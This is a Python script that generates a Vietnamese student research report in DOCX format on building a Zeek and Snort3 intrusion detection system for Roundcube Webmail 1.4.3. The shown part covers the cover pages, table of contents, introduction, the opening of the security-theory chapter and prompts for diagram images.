#!/usr/bin/env python3
"""
Script tạo báo cáo NCKH dạng DOCX - Hệ thống phát hiện xâm nhập IDS
Báo cáo ~50 trang chi tiết, bìa theo mẫu Học viện Kỹ thuật Quân sự
"""

from docx import Document
from docx.shared import Inches, Pt, Cm, RGBColor
from docx.enum.text import WD_ALIGN_PARAGRAPH
from docx.enum.table import WD_TABLE_ALIGNMENT
from docx.enum.style import WD_STYLE_TYPE
from docx.oxml.ns import qn, nsdecls
from docx.oxml import parse_xml
import os

doc = Document()

# ============================================================
# SETUP STYLES
# ============================================================
style = doc.styles['Normal']
font = style.font
font.name = 'Times New Roman'
font.size = Pt(13)
style.paragraph_format.line_spacing = 1.5
style.paragraph_format.space_after = Pt(6)

rpr = style.element.get_or_add_rPr()
rFonts = parse_xml(f'<w:rFonts {nsdecls("w")} w:eastAsia="Times New Roman"/>')
rpr.append(rFonts)

for section in doc.sections:
    section.top_margin = Cm(2.5)
    section.bottom_margin = Cm(2.5)
    section.left_margin = Cm(3.5)
    section.right_margin = Cm(2)

for i in range(1, 4):
    hs = doc.styles[f'Heading {i}']
    hs.font.name = 'Times New Roman'
    hs.font.bold = True
    hs.font.color.rgb = RGBColor(0, 0, 0)
    hs.paragraph_format.space_before = Pt(18)
    hs.paragraph_format.space_after = Pt(10)
    rpr_h = hs.element.get_or_add_rPr()
    rFonts_h = parse_xml(f'<w:rFonts {nsdecls("w")} w:eastAsia="Times New Roman"/>')
    rpr_h.append(rFonts_h)

doc.styles['Heading 1'].font.size = Pt(16)
doc.styles['Heading 2'].font.size = Pt(14)
doc.styles['Heading 3'].font.size = Pt(13)

LOGO_PATH = r"D:\DoiMay\NCKH\bia_img_rId8.jpeg"
BORDER_PATH = r"D:\DoiMay\NCKH\bia_img_rId7.jpeg"

def add_bold_para(text, size=13, align=WD_ALIGN_PARAGRAPH.LEFT):
    p = doc.add_paragraph()
    p.alignment = align
    run = p.add_run(text)
    run.bold = True
    run.font.size = Pt(size)
    run.font.name = 'Times New Roman'
    return p

def add_para(text, bold=False, italic=False, size=13, align=WD_ALIGN_PARAGRAPH.JUSTIFY):
    p = doc.add_paragraph()
    p.alignment = align
    run = p.add_run(text)
    run.bold = bold
    run.italic = italic
    run.font.size = Pt(size)
    run.font.name = 'Times New Roman'
    return p

def add_code_block(text):
    p = doc.add_paragraph()
    p.paragraph_format.left_indent = Cm(1)
    p.paragraph_format.space_before = Pt(6)
    p.paragraph_format.space_after = Pt(6)
    run = p.add_run(text)
    run.font.name = 'Consolas'
    run.font.size = Pt(10)
    return p

def add_table(headers, rows, col_widths=None):
    table = doc.add_table(rows=1 + len(rows), cols=len(headers))
    table.style = 'Table Grid'
    table.alignment = WD_TABLE_ALIGNMENT.CENTER
    for i, h in enumerate(headers):
        cell = table.rows[0].cells[i]
        cell.text = ''
        p = cell.paragraphs[0]
        run = p.add_run(h)
        run.bold = True
        run.font.size = Pt(11)
        run.font.name = 'Times New Roman'
        p.alignment = WD_ALIGN_PARAGRAPH.CENTER
        shading = parse_xml(f'<w:shd {nsdecls("w")} w:fill="D9E2F3"/>')
        cell._tc.get_or_add_tcPr().append(shading)
    for r_idx, row in enumerate(rows):
        for c_idx, val in enumerate(row):
            cell = table.rows[r_idx + 1].cells[c_idx]
            cell.text = ''
            p = cell.paragraphs[0]
            run = p.add_run(str(val))
            run.font.size = Pt(11)
            run.font.name = 'Times New Roman'
    if col_widths:
        for i, w in enumerate(col_widths):
            for row in table.rows:
                row.cells[i].width = Cm(w)
    doc.add_paragraph()
    return table

def add_caption(text):
    p = doc.add_paragraph()
    p.alignment = WD_ALIGN_PARAGRAPH.CENTER
    run = p.add_run(text)
    run.italic = True
    run.font.size = Pt(11)
    run.font.name = 'Times New Roman'
    return p

def add_image_placeholder(figure_label, prompt_text):
    """Thêm khung placeholder cho ảnh cần vẽ bằng Gemini"""
    p = doc.add_paragraph()
    p.alignment = WD_ALIGN_PARAGRAPH.CENTER
    p.paragraph_format.space_before = Pt(12)
    p.paragraph_format.space_after = Pt(4)
    run = p.add_run(f'[CHỖ CHÈN ẢNH - {figure_label}]')
    run.bold = True
    run.font.size = Pt(12)
    run.font.name = 'Times New Roman'
    run.font.color.rgb = RGBColor(255, 0, 0)
    add_caption(figure_label)
    return prompt_text  # return prompt for collection

# ============================================================
# BÌA 1 - TRANG BÌA NGOÀI (theo mẫu Học viện KTQS)
# ============================================================
# Khung viền trang trí
if os.path.exists(BORDER_PATH):
    p = doc.add_paragraph()
    p.alignment = WD_ALIGN_PARAGRAPH.CENTER
    run = p.add_run()
    run.add_picture(BORDER_PATH, width=Cm(16), height=Cm(22))

doc.add_page_break()

# Bìa chính với logo
if os.path.exists(LOGO_PATH):
    p = doc.add_paragraph()
    p.alignment = WD_ALIGN_PARAGRAPH.CENTER
    run = p.add_run()
    run.add_picture(LOGO_PATH, width=Cm(3))

add_bold_para('BỘ QUỐC PHÒNG', 14, WD_ALIGN_PARAGRAPH.CENTER)
add_bold_para('HỌC VIỆN KỸ THUẬT QUÂN SỰ', 14, WD_ALIGN_PARAGRAPH.CENTER)
p = doc.add_paragraph()
p.alignment = WD_ALIGN_PARAGRAPH.CENTER
run = p.add_run('-------------')
run.bold = True

for _ in range(2):
    doc.add_paragraph()

add_bold_para('BÁO CÁO KẾT QUẢ', 16, WD_ALIGN_PARAGRAPH.CENTER)
add_bold_para('ĐỀ TÀI NGHIÊN CỨU KHOA HỌC', 16, WD_ALIGN_PARAGRAPH.CENTER)

doc.add_paragraph()

# Tên đề tài
p = doc.add_paragraph()
p.alignment = WD_ALIGN_PARAGRAPH.CENTER
run = p.add_run('XÂY DỰNG HỆ THỐNG PHÁT HIỆN XÂM NHẬP (IDS)\nGIÁM SÁT VÀ PHÂN TÍCH TẤN CÔNG\nTRÊN ROUNDCUBE WEBMAIL 1.4.3')
run.bold = True
run.font.size = Pt(16)
run.font.name = 'Times New Roman'

for _ in range(2):
    doc.add_paragraph()

# Thông tin đề tài
add_para('Lĩnh vực đăng ký thực hiện: An toàn thông tin', size=13, align=WD_ALIGN_PARAGRAPH.JUSTIFY)

p = doc.add_paragraph()
p.alignment = WD_ALIGN_PARAGRAPH.JUSTIFY
run = p.add_run('Thành phần tham gia:\t')
run.bold = True
run.font.size = Pt(13)
run.font.name = 'Times New Roman'
run2 = p.add_run('Phan Thanh Tùng')
run2.font.size = Pt(13)
run2.font.name = 'Times New Roman'

p = doc.add_paragraph()
p.alignment = WD_ALIGN_PARAGRAPH.JUSTIFY
run = p.add_run('Cán bộ hướng dẫn:\t')
run.bold = True
run.font.size = Pt(13)
run.font.name = 'Times New Roman'
run2 = p.add_run('................................')
run2.font.size = Pt(13)
run2.font.name = 'Times New Roman'

for _ in range(4):
    doc.add_paragraph()

add_bold_para('HÀ NỘI Tháng 3 năm 2026', 13, WD_ALIGN_PARAGRAPH.CENTER)

doc.add_page_break()

# ============================================================
# BÌA 2 - TRANG BÌA TRONG
# ============================================================
if os.path.exists(LOGO_PATH):
    p = doc.add_paragraph()
    p.alignment = WD_ALIGN_PARAGRAPH.CENTER
    run = p.add_run()
    run.add_picture(LOGO_PATH, width=Cm(3))

add_bold_para('BỘ QUỐC PHÒNG', 14, WD_ALIGN_PARAGRAPH.CENTER)
add_bold_para('HỌC VIỆN KỸ THUẬT QUÂN SỰ', 14, WD_ALIGN_PARAGRAPH.CENTER)

for _ in range(2):
    doc.add_paragraph()

add_bold_para('BÁO CÁO KẾT QUẢ', 16, WD_ALIGN_PARAGRAPH.CENTER)
add_bold_para('ĐỀ TÀI NGHIÊN CỨU KHOA HỌC', 16, WD_ALIGN_PARAGRAPH.CENTER)

doc.add_paragraph()

p = doc.add_paragraph()
p.alignment = WD_ALIGN_PARAGRAPH.CENTER
run = p.add_run('XÂY DỰNG HỆ THỐNG PHÁT HIỆN XÂM NHẬP (IDS)\nGIÁM SÁT VÀ PHÂN TÍCH TẤN CÔNG\nTRÊN ROUNDCUBE WEBMAIL 1.4.3')
run.bold = True
run.font.size = Pt(16)
run.font.name = 'Times New Roman'

for _ in range(2):
    doc.add_paragraph()

add_para('Lĩnh vực đăng ký thực hiện: An toàn thông tin', size=13, align=WD_ALIGN_PARAGRAPH.JUSTIFY)

p = doc.add_paragraph()
p.alignment = WD_ALIGN_PARAGRAPH.JUSTIFY
run = p.add_run('Thành phần tham gia:\t')
run.bold = True
run.font.size = Pt(13)
run.font.name = 'Times New Roman'
run2 = p.add_run('Phan Thanh Tùng')
run2.font.size = Pt(13)
run2.font.name = 'Times New Roman'

p = doc.add_paragraph()
p.alignment = WD_ALIGN_PARAGRAPH.JUSTIFY
run = p.add_run('Cán bộ hướng dẫn:\t')
run.bold = True
run.font.size = Pt(13)
run.font.name = 'Times New Roman'
run2 = p.add_run('................................')
run2.font.size = Pt(13)
run2.font.name = 'Times New Roman'

for _ in range(5):
    doc.add_paragraph()

add_bold_para('HÀ NỘI Tháng 3 năm 2026', 13, WD_ALIGN_PARAGRAPH.CENTER)

doc.add_page_break()

# ============================================================
# Collect all Gemini prompts
# ============================================================
gemini_prompts = {}

# ============================================================
# LỜI CẢM ƠN
# ============================================================
add_bold_para('LỜI CẢM ƠN', 16, WD_ALIGN_PARAGRAPH.CENTER)
doc.add_paragraph()
add_para('Trước hết, em xin gửi lời cảm ơn chân thành đến giảng viên hướng dẫn đã tận tình chỉ bảo, định hướng nghiên cứu và đóng góp những ý kiến quý báu trong suốt quá trình thực hiện đề tài nghiên cứu khoa học này.')
add_para('Em cũng xin cảm ơn các thầy cô trong Khoa Công nghệ Thông tin đã trang bị cho em những kiến thức nền tảng về an toàn thông tin, mạng máy tính và lập trình, làm cơ sở để em có thể thực hiện nghiên cứu này.')
add_para('Cuối cùng, em xin cảm ơn gia đình và bạn bè đã luôn động viên, hỗ trợ em trong suốt quá trình học tập và nghiên cứu.')
add_para('Mặc dù đã cố gắng hết sức, báo cáo không tránh khỏi những thiếu sót. Em rất mong nhận được sự góp ý của quý thầy cô và bạn đọc để đề tài được hoàn thiện hơn.')
doc.add_paragraph()
p = add_para('Sinh viên thực hiện', align=WD_ALIGN_PARAGRAPH.RIGHT)
p = add_bold_para('Phan Thanh Tùng', 13, WD_ALIGN_PARAGRAPH.RIGHT)

doc.add_page_break()

# ============================================================
# MỤC LỤC
# ============================================================
add_bold_para('MỤC LỤC', 16, WD_ALIGN_PARAGRAPH.CENTER)
doc.add_paragraph()
toc_items = [
    'LỜI CẢM ƠN',
    'MỤC LỤC',
    'DANH MỤC BẢNG BIỂU',
    'DANH MỤC HÌNH VẼ',
    'DANH MỤC TỪ VIẾT TẮT',
    'MỞ ĐẦU',
    'CHƯƠNG 1. TỔNG QUAN VỀ AN TOÀN THÔNG TIN VÀ HỆ THỐNG PHÁT HIỆN XÂM NHẬP',
    '  1.1. Tổng quan về an toàn thông tin mạng',
    '  1.2. Các mối đe dọa đối với ứng dụng web',
    '  1.3. Hệ thống phát hiện xâm nhập (IDS)',
    '  1.4. Các công nghệ IDS phổ biến',
    '  1.5. Roundcube Webmail và các lỗ hổng bảo mật',
    'CHƯƠNG 2. PHÂN TÍCH VÀ THIẾT KẾ HỆ THỐNG',
    '  2.1. Yêu cầu hệ thống',
    '  2.2. Kiến trúc tổng thể',
    '  2.3. Thiết kế hệ thống mục tiêu (Roundcube)',
    '  2.4. Thiết kế hệ thống giám sát (Zeek IDS)',
    '  2.5. Thiết kế bộ phân tích (Snort3 Rule Engine)',
    '  2.6. Thiết kế Dashboard hiển thị',
    'CHƯƠNG 3. TRIỂN KHAI HỆ THỐNG',
    '  3.1. Môi trường triển khai',
    '  3.2. Triển khai hệ thống Roundcube Webmail',
    '  3.3. Triển khai Zeek IDS',
    '  3.4. Triển khai Snort3 Rule Engine và Flask Backend',
    '  3.5. Triển khai Dashboard Web UI',
    'CHƯƠNG 4. THỬ NGHIỆM VÀ ĐÁNH GIÁ',
    '  4.1. Kịch bản thử nghiệm',
    '  4.2. Thử nghiệm trinh sát (Reconnaissance)',
    '  4.3. Thử nghiệm khai thác RCE (CVE-2020-12641)',
    '  4.4. Thử nghiệm phát hiện các loại tấn công web',
    '  4.5. Kết quả phát hiện trên Dashboard',
    '  4.6. Đánh giá hiệu quả hệ thống',
    'CHƯƠNG 5. KẾT LUẬN VÀ HƯỚNG PHÁT TRIỂN',
    '  5.1. Kết luận',
    '  5.2. Đóng góp của đề tài',
    '  5.3. Hạn chế',
    '  5.4. Hướng phát triển',
    'TÀI LIỆU THAM KHẢO',
    'PHỤ LỤC',
]
for item in toc_items:
    p = doc.add_paragraph()
    run = p.add_run(item)
    run.font.size = Pt(13)
    run.font.name = 'Times New Roman'

doc.add_page_break()

# ============================================================
# DANH MỤC BẢNG BIỂU
# ============================================================
add_bold_para('DANH MỤC BẢNG BIỂU', 16, WD_ALIGN_PARAGRAPH.CENTER)
doc.add_paragraph()
tables_list = [
    'Bảng 1.1. Các lỗ hổng ứng dụng web phổ biến (OWASP)',
    'Bảng 1.2. So sánh NIDS và HIDS',
    'Bảng 1.3. Các CVE liên quan đến Roundcube Webmail',
    'Bảng 2.1. Các dịch vụ Docker trong hệ thống mục tiêu',
    'Bảng 2.2. Các cổng dịch vụ được mở',
    'Bảng 2.3. Các module giao thức Zeek',
    'Bảng 2.4. Cấu trúc bản ghi http_post_body.log',
    'Bảng 2.5. Các file log đầu ra của Zeek',
    'Bảng 2.6. Phân loại mức độ nghiêm trọng theo classtype',
    'Bảng 2.7. Các API endpoint của Flask backend',
    'Bảng 3.1. Cấu hình môi trường phát triển',
    'Bảng 3.2. Sự kiện Zeek và hành động tương ứng',
    'Bảng 4.1. Kết quả quét thư mục (Directory Scan)',
    'Bảng 4.2. Kết quả phát hiện tấn công RCE',
    'Bảng 4.3. Tổng hợp kết quả phát hiện các loại tấn công',
    'Bảng 4.4. So sánh với các giải pháp IDS khác',
]
for t in tables_list:
    add_para(t, size=12)

doc.add_page_break()

# ============================================================
# DANH MỤC HÌNH VẼ
# ============================================================
add_bold_para('DANH MỤC HÌNH VẼ', 16, WD_ALIGN_PARAGRAPH.CENTER)
doc.add_paragraph()
figures_list = [
    'Hình 1.1. Mô hình bảo mật CIA Triad',
    'Hình 1.2. Mô hình phòng thủ theo chiều sâu (Defense-in-Depth)',
    'Hình 1.3. Kiến trúc hệ thống IDS tổng quát',
    'Hình 1.4. Giao diện đăng nhập Roundcube Webmail 1.4.3',
    'Hình 2.1. Kiến trúc tổng thể hệ thống IDS 4 tầng',
    'Hình 2.2. Sơ đồ Docker Compose - Hệ thống mục tiêu Roundcube',
    'Hình 2.3. Cơ chế chia sẻ network namespace giữa Zeek và Roundcube',
    'Hình 2.4. Luồng xử lý POST body trong module HTTPPostBody',
    'Hình 2.5. Quy trình matching Snort rule với dữ liệu Zeek log',
    'Hình 2.6. Giao diện Dashboard Web UI - Trang Overview',
    'Hình 3.1. Cấu trúc thư mục dự án',
    'Hình 4.1. Luồng tấn công RCE CVE-2020-12641 end-to-end',
    'Hình 4.2. Dashboard hiển thị IDS alerts sau thử nghiệm',
    'Hình 4.3. Biểu đồ tỷ lệ phát hiện theo loại tấn công',
]
for f in figures_list:
    add_para(f, size=12)

doc.add_page_break()

# ============================================================
# DANH MỤC TỪ VIẾT TẮT
# ============================================================
add_bold_para('DANH MỤC TỪ VIẾT TẮT', 16, WD_ALIGN_PARAGRAPH.CENTER)
doc.add_paragraph()
add_table(
    ['STT', 'Từ viết tắt', 'Tiếng Anh', 'Tiếng Việt'],
    [
        ['1', 'IDS', 'Intrusion Detection System', 'Hệ thống phát hiện xâm nhập'],
        ['2', 'IPS', 'Intrusion Prevention System', 'Hệ thống ngăn chặn xâm nhập'],
        ['3', 'NIDS', 'Network-based IDS', 'IDS dựa trên mạng'],
        ['4', 'HIDS', 'Host-based IDS', 'IDS dựa trên máy chủ'],
        ['5', 'CVE', 'Common Vulnerabilities and Exposures', 'Danh sách lỗ hổng phổ biến'],
        ['6', 'RCE', 'Remote Code Execution', 'Thực thi mã từ xa'],
        ['7', 'SQLi', 'SQL Injection', 'Tiêm mã SQL'],
        ['8', 'XSS', 'Cross-Site Scripting', 'Kịch bản chéo trang'],
        ['9', 'LFI', 'Local File Inclusion', 'Chèn file cục bộ'],
        ['10', 'RFI', 'Remote File Inclusion', 'Chèn file từ xa'],
        ['11', 'DoS', 'Denial of Service', 'Tấn công từ chối dịch vụ'],
        ['12', 'SMTP', 'Simple Mail Transfer Protocol', 'Giao thức gửi mail'],
        ['13', 'IMAP', 'Internet Message Access Protocol', 'Giao thức truy cập mail'],
        ['14', 'TSV', 'Tab-Separated Values', 'Giá trị phân tách bằng tab'],
        ['15', 'API', 'Application Programming Interface', 'Giao diện lập trình ứng dụng'],
        ['16', 'PCRE', 'Perl Compatible Regular Expression', 'Biểu thức chính quy'],
        ['17', 'MTA', 'Mail Transfer Agent', 'Tác nhân chuyển mail'],
        ['18', 'MDA', 'Mail Delivery Agent', 'Tác nhân phân phối mail'],
    ],
    col_widths=[1.5, 2, 5, 5]
)

doc.add_page_break()

# ============================================================
# MỞ ĐẦU
# ============================================================
doc.add_heading('MỞ ĐẦU', level=1)

doc.add_heading('1. Lý do chọn đề tài', level=2)
add_para('Trong bối cảnh chuyển đổi số diễn ra mạnh mẽ, các hệ thống thông tin và dịch vụ trực tuyến ngày càng trở thành mục tiêu của các cuộc tấn công mạng tinh vi. Theo báo cáo của Symantec và Kaspersky, số lượng các cuộc tấn công nhắm vào ứng dụng web tăng trung bình 30-40% mỗi năm. Trong đó, hệ thống email - một trong những dịch vụ quan trọng nhất của mọi tổ chức - luôn là mục tiêu hàng đầu của tin tặc.')
add_para('Roundcube Webmail là một trong những ứng dụng webmail mã nguồn mở được sử dụng rộng rãi trên toàn thế giới. Tuy nhiên, các phiên bản cũ của Roundcube, đặc biệt là phiên bản 1.4.3, tồn tại nhiều lỗ hổng bảo mật nghiêm trọng, bao gồm lỗ hổng thực thi mã từ xa (Remote Code Execution - RCE) qua CVE-2020-12641. Lỗ hổng này cho phép kẻ tấn công kiểm soát hoàn toàn máy chủ mail thông qua việc tiêm cấu hình độc hại vào tham số im_convert_path.')
add_para('Hệ thống Phát hiện Xâm nhập (Intrusion Detection System - IDS) đóng vai trò quan trọng trong việc giám sát, phân tích và cảnh báo các hoạt động đáng ngờ trên mạng. Việc xây dựng một hệ thống IDS chuyên biệt cho ứng dụng webmail không chỉ giúp phát hiện sớm các cuộc tấn công mà còn cung cấp dữ liệu quan trọng để nghiên cứu và cải thiện an ninh mạng.')
add_para('Xuất phát từ những lý do trên, đề tài "Xây dựng Hệ thống Phát hiện Xâm nhập (IDS) - Giám sát và Phân tích Tấn công trên Roundcube Webmail 1.4.3" được lựa chọn nhằm nghiên cứu, thiết kế và triển khai một hệ thống IDS hoàn chỉnh có khả năng phát hiện đa dạng các loại tấn công mạng trong môi trường thực nghiệm.')

doc.add_heading('2. Mục tiêu nghiên cứu', level=2)
add_para('Đề tài hướng đến các mục tiêu cụ thể sau:')
add_para('- Nghiên cứu lý thuyết về hệ thống phát hiện xâm nhập, các phương pháp phát hiện tấn công và các lỗ hổng bảo mật trên ứng dụng webmail.')
add_para('- Xây dựng môi trường thực nghiệm hoàn chỉnh với hệ thống Roundcube Webmail 1.4.3 có chứa lỗ hổng bảo mật đã biết, triển khai hoàn toàn trên nền tảng Docker.')
add_para('- Thiết kế và triển khai hệ thống IDS đa tầng kết hợp: thu thập lưu lượng mạng bằng Zeek, phân tích dữ liệu bằng bộ luật Snort3 Community Rules (4.017 luật), và hiển thị kết quả trên Dashboard web trực quan.')
add_para('- Phát triển module Zeek tùy chỉnh (HTTPPostBody) để bắt và ghi log nội dung POST body - một thành phần quan trọng mà Zeek mặc định không hỗ trợ.')
add_para('- Viết các script tấn công mô phỏng để kiểm tra và đánh giá hiệu quả phát hiện của hệ thống IDS.')

doc.add_heading('3. Đối tượng và phạm vi nghiên cứu', level=2)
add_para('Đối tượng nghiên cứu: Hệ thống phát hiện xâm nhập mạng (Network IDS), lỗ hổng bảo mật trên Roundcube Webmail phiên bản 1.4.3, bộ luật phát hiện tấn công Snort3 Community Rules, công cụ phân tích lưu lượng mạng Zeek.')
add_para('Phạm vi nghiên cứu: Đề tài tập trung vào việc phát hiện các cuộc tấn công web phổ biến nhắm vào ứng dụng webmail bao gồm: SQL Injection, Cross-Site Scripting (XSS), Path Traversal, Remote/Local File Inclusion, Command Injection, và đặc biệt là lỗ hổng RCE CVE-2020-12641. Hệ thống được triển khai trong môi trường Docker trên mạng nội bộ.')

doc.add_heading('4. Phương pháp nghiên cứu', level=2)
add_para('- Phương pháp nghiên cứu tài liệu: Tìm hiểu, tổng hợp các tài liệu về IDS, Zeek, Snort, Docker, và các lỗ hổng bảo mật web.')
add_para('- Phương pháp thực nghiệm: Xây dựng môi trường lab hoàn chỉnh, triển khai hệ thống và thực hiện các cuộc tấn công mô phỏng để đánh giá hiệu quả.')
add_para('- Phương pháp phân tích: Phân tích dữ liệu log thu được từ hệ thống giám sát, đánh giá tỷ lệ phát hiện đúng (true positive) và tỷ lệ bỏ sót (false negative).')

doc.add_heading('5. Cấu trúc báo cáo', level=2)
add_para('Báo cáo được tổ chức thành 5 chương:')
add_para('- Chương 1: Tổng quan về an toàn thông tin và hệ thống phát hiện xâm nhập - trình bày cơ sở lý thuyết.')
add_para('- Chương 2: Phân tích và thiết kế hệ thống - mô tả kiến trúc và thiết kế chi tiết từng thành phần.')
add_para('- Chương 3: Triển khai hệ thống - hướng dẫn cài đặt, cấu hình và mã nguồn chính.')
add_para('- Chương 4: Thử nghiệm và đánh giá - trình bày kết quả thử nghiệm và đánh giá hiệu quả.')
add_para('- Chương 5: Kết luận và hướng phát triển.')

doc.add_page_break()

# ============================================================
# CHƯƠNG 1
# ============================================================
doc.add_heading('CHƯƠNG 1. TỔNG QUAN VỀ AN TOÀN THÔNG TIN VÀ HỆ THỐNG PHÁT HIỆN XÂM NHẬP', level=1)

doc.add_heading('1.1. Tổng quan về an toàn thông tin mạng', level=2)
add_para('An toàn thông tin mạng (Network Security) là lĩnh vực nghiên cứu và áp dụng các biện pháp nhằm bảo vệ tính bí mật (Confidentiality), tính toàn vẹn (Integrity) và tính sẵn sàng (Availability) của dữ liệu và hệ thống thông tin trước các mối đe dọa từ bên ngoài và bên trong tổ chức.')
add_para('Mô hình bảo mật CIA Triad (Confidentiality - Integrity - Availability) là nền tảng của mọi chiến lược an ninh mạng:')

# HÌNH 1.1 - CIA Triad
gemini_prompts['Hình 1.1'] = """Vẽ sơ đồ mô hình CIA Triad chuyên nghiệp, phong cách flat design trên nền trắng:
- Tam giác đều ở giữa với 3 đỉnh, mỗi đỉnh là một vòng tròn màu khác nhau:
  + Đỉnh trên: "Confidentiality" (Bí mật) - màu xanh dương, icon khóa
  + Đỉnh trái dưới: "Integrity" (Toàn vẹn) - màu xanh lá, icon shield/khiên
  + Đỉnh phải dưới: "Availability" (Sẵn sàng) - màu cam, icon check/tick
- Ở giữa tam giác ghi "CIA Triad"
- Các cạnh tam giác có mũi tên 2 chiều thể hiện liên kết
- Phía dưới mỗi vòng tròn có text mô tả ngắn bằng tiếng Anh
- Kích thước 16:9, nền trắng, font sans-serif, không có text tiếng Việt"""
add_image_placeholder('Hình 1.1. Mô hình bảo mật CIA Triad', gemini_prompts['Hình 1.1'])

add_para('- Tính bí mật (Confidentiality): Đảm bảo thông tin chỉ được truy cập bởi những người được phép. Các biện pháp bao gồm mã hóa dữ liệu, kiểm soát truy cập, xác thực đa yếu tố.')
add_para('- Tính toàn vẹn (Integrity): Đảm bảo dữ liệu không bị sửa đổi trái phép trong quá trình lưu trữ và truyền tải. Sử dụng hàm băm (hash), chữ ký số, kiểm tra tổng (checksum).')
add_para('- Tính sẵn sàng (Availability): Đảm bảo hệ thống và dữ liệu luôn sẵn sàng phục vụ khi cần. Áp dụng dự phòng, cân bằng tải, phòng chống tấn công từ chối dịch vụ (DoS/DDoS).')

add_para('Mô hình phòng thủ theo chiều sâu (Defense-in-Depth) là chiến lược bảo mật đa tầng, trong đó nhiều lớp bảo vệ được triển khai đồng thời:')

# HÌNH 1.2 - Defense in Depth
gemini_prompts['Hình 1.2'] = """Vẽ sơ đồ mô hình Defense-in-Depth (phòng thủ theo chiều sâu), phong cách infographic chuyên nghiệp, nền trắng:
- 5 vòng tròn đồng tâm (concentric circles), từ ngoài vào trong:
  + Vòng ngoài cùng (màu xanh dương nhạt): "Network Security" - Firewall, IDS/IPS, VPN
  + Vòng thứ 2 (màu xanh lá nhạt): "Host Security" - Antivirus, HIDS, OS Hardening
  + Vòng thứ 3 (màu vàng nhạt): "Application Security" - WAF, Input Validation
  + Vòng thứ 4 (màu cam nhạt): "Data Security" - Encryption, Access Control
  + Vòng trong cùng (màu đỏ nhạt): "Physical Security" - Badges, Locks, CCTV
- Mũi tên đỏ từ bên ngoài cố gắng xuyên qua các lớp (attacker)
- Mỗi lớp có icon minh họa nhỏ
- Tiêu đề: "Defense-in-Depth Model"
- Kích thước 16:9, font sans-serif, toàn bộ tiếng Anh"""
add_image_placeholder('Hình 1.2. Mô hình phòng thủ theo chiều sâu (Defense-in-Depth)', gemini_prompts['Hình 1.2'])

add_para('- Tầng mạng (Network Layer): Firewall, IDS/IPS, VPN, phân đoạn mạng.')
add_para('- Tầng máy chủ (Host Layer): Antivirus, HIDS, hardening hệ điều hành.')
add_para('- Tầng ứng dụng (Application Layer): WAF, input validation, secure coding.')
add_para('- Tầng dữ liệu (Data Layer): Mã hóa, backup, access control.')
add_para('- Tầng con người (Human Layer): Đào tạo nhận thức bảo mật, chính sách.')

doc.add_heading('1.2. Các mối đe dọa đối với ứng dụng web', level=2)
add_para('Ứng dụng web là mục tiêu phổ biến nhất của các cuộc tấn công mạng do tính chất phải tiếp xúc trực tiếp với Internet. Theo OWASP (Open Web Application Security Project), các lỗ hổng phổ biến nhất bao gồm:')

add_table(
    ['STT', 'Lỗ hổng', 'Mô tả', 'Mức nguy hiểm'],
    [
        ['1', 'SQL Injection', 'Tiêm câu truy vấn SQL độc hại qua đầu vào người dùng để truy cập, sửa đổi hoặc xóa dữ liệu', 'Nghiêm trọng'],
        ['2', 'Cross-Site Scripting (XSS)', 'Chèn mã JavaScript độc hại vào trang web, thực thi trên trình duyệt nạn nhân', 'Cao'],
        ['3', 'Path Traversal', 'Sử dụng ký tự ../ để truy cập file nằm ngoài thư mục web gốc', 'Cao'],
        ['4', 'Remote File Inclusion', 'Chèn file từ máy chủ từ xa vào ứng dụng web, thực thi mã độc', 'Nghiêm trọng'],
        ['5', 'Local File Inclusion', 'Chèn file cục bộ từ hệ thống máy chủ vào ứng dụng', 'Cao'],
        ['6', 'Command Injection', 'Tiêm lệnh hệ điều hành qua đầu vào ứng dụng', 'Nghiêm trọng'],
        ['7', 'Remote Code Execution', 'Thực thi mã từ xa trên máy chủ, kiểm soát hoàn toàn hệ thống', 'Nghiêm trọng'],
    ],
    col_widths=[1, 3, 7, 2.5]
)
add_caption('Bảng 1.1. Các lỗ hổng ứng dụng web phổ biến (OWASP)')

doc.add_heading('1.3. Hệ thống phát hiện xâm nhập (IDS)', level=2)

doc.add_heading('1.3.1. Khái niệm', level=3)
add_para('Hệ thống Phát hiện Xâm nhập (Intrusion Detection System - IDS) là một hệ thống phần mềm hoặc phần cứng có chức năng giám sát lưu lượng mạng hoặc hoạt động hệ thống để phát hiện các hành vi đáng ngờ, vi phạm chính sách hoặc tấn công. IDS hoạt động ở chế độ thụ động (passive), tức là chỉ phát hiện và cảnh báo mà không tự động chặn tấn công.')

# HÌNH 1.3 - IDS Architecture
gemini_prompts['Hình 1.3'] = """Vẽ sơ đồ kiến trúc hệ thống IDS tổng quát, phong cách technical diagram, nền trắng:
- Bên trái: "Internet" (icon đám mây) với mũi tên traffic vào
- Giữa phía trên: "Firewall" (icon tường lửa)
- Bên phải Firewall: "Internal Network" gồm nhiều icon server và PC
- Phía dưới switch/hub: "Network TAP / SPAN Port" kết nối xuống
- Phía dưới TAP: "IDS Sensor" (hộp lớn màu xanh) chứa:
  + Packet Capture Engine
  + Protocol Decoder
  + Detection Engine (Signature + Anomaly)
  + Alert Generator
- Mũi tên từ IDS đến: "Management Console" (icon màn hình) hiển thị alerts
- Mũi tên từ IDS đến: "Log Storage" (icon database)
- Luồng dữ liệu: Traffic → TAP → IDS → Alerts
- Kích thước 16:9, font sans-serif, toàn bộ tiếng Anh"""
add_image_placeholder('Hình 1.3. Kiến trúc hệ thống IDS tổng quát', gemini_prompts['Hình 1.3'])

doc.add_heading('1.3.2. Phân loại IDS', level=3)
add_para('Có hai loại IDS chính dựa trên vị trí triển khai:')
add_para('Network-based IDS (NIDS): Được triển khai tại các điểm chiến lược trong mạng để giám sát lưu lượng mạng đi qua. NIDS phân tích các gói tin mạng (packet) để tìm kiếm dấu hiệu tấn công. Ưu điểm: giám sát toàn bộ mạng từ một điểm. Nhược điểm: không phân tích được lưu lượng mã hóa.')
add_para('Host-based IDS (HIDS): Được cài đặt trực tiếp trên máy chủ cần bảo vệ, giám sát các hoạt động cục bộ như thay đổi file, log hệ thống, tiến trình. Ưu điểm: phát hiện được tấn công từ bên trong. Nhược điểm: cần cài đặt trên từng máy.')

add_table(
    ['Tiêu chí', 'NIDS', 'HIDS'],
    [
        ['Vị trí', 'Trên mạng (switch, router)', 'Trên từng máy chủ'],
        ['Dữ liệu giám sát', 'Gói tin mạng (packets)', 'Log hệ thống, file system'],
        ['Phạm vi', 'Toàn mạng', 'Một máy chủ'],
        ['Mã hóa', 'Không giải mã được TLS', 'Thấy dữ liệu sau giải mã'],
        ['Hiệu suất', 'Không ảnh hưởng máy chủ', 'Tốn tài nguyên máy chủ'],
